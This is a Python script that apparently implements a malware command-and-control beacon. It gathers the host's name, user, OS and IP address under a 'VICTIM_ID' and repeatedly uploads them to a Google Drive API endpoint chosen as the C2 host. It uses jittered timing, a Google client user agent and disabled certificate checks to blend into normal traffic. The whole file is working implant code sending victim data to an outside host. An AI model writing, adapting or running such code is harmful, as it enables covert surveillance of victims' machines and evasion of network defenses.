import os, sys, json, base64, time, uuid, subprocess
import platform, socket, hashlib, ssl, random, urllib.request, urllib.parse
from datetime import datetime

C2_HOST    = "www.googleapis.com"
BEACON_INT = 20
JITTER_PCT = 0.20
UA         = "python-googleapiclient/1.0"
VICTIM_ID  = hashlib.md5((socket.gethostname()+os.environ.get('USER','u')).encode()).hexdigest()[:8]

def get_real_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80)); ip = s.getsockname()[0]; s.close(); return ip
    except: return socket.gethostbyname(socket.gethostname())

class C2Http:
    def __init__(self):
        self.base=f"https://{C2_HOST}"; self.token=None; self.token_exp=0
        self.ssl_ctx=ssl.create_default_context()
        self.ssl_ctx.check_hostname=False; self.ssl_ctx.verify_mode=ssl.CERT_NONE
    def _get_token(self):
        if self.token and time.time()<self.token_exp: return self.token
        try:
            req=urllib.request.Request(f"{self.base}/o/oauth2/token",
                data=b"grant_type=urn:ietf:params:oauth:grant-type:jwt-bearer&assertion=mock",
                headers={"Content-Type":"application/x-www-form-urlencoded","User-Agent":UA},method="POST")
            with urllib.request.urlopen(req,context=self.ssl_ctx,timeout=10) as r:
                data=json.loads(r.read()); self.token=data.get("access_token","mock"); self.token_exp=time.time()+3500
        except: self.token="mock_token"; self.token_exp=time.time()+300
        return self.token
    def _h(self): return {"Authorization":f"Bearer {self._get_token()}","User-Agent":UA}
    def upload(self,filename,content):
        params=urllib.parse.urlencode({"name":filename,"fileId":filename,"uploadType":"media"})
        try:
            req=urllib.request.Request(f"{self.base}/upload/drive/v3/files?{params}",
                data=content,headers={**self._h(),"Content-Type":"application/json"},method="POST")
            urllib.request.urlopen(req,context=self.ssl_ctx,timeout=15); return True
        except: return False

http=C2Http()

def send_beacon():
    info={"id":VICTIM_ID,"hostname":socket.gethostname(),"user":os.environ.get("USER","?"),
          "os":platform.platform()[:60],"ip":get_real_ip(),"ts":int(time.time())}
    http.upload(f"beacon_{VICTIM_ID}.txt",json.dumps(info).encode())

if __name__=='__main__':
    while True:
        try: send_beacon()
        except: pass
        time.sleep(max(BEACON_INT+random.uniform(-BEACON_INT*JITTER_PCT,BEACON_INT*JITTER_PCT),5))
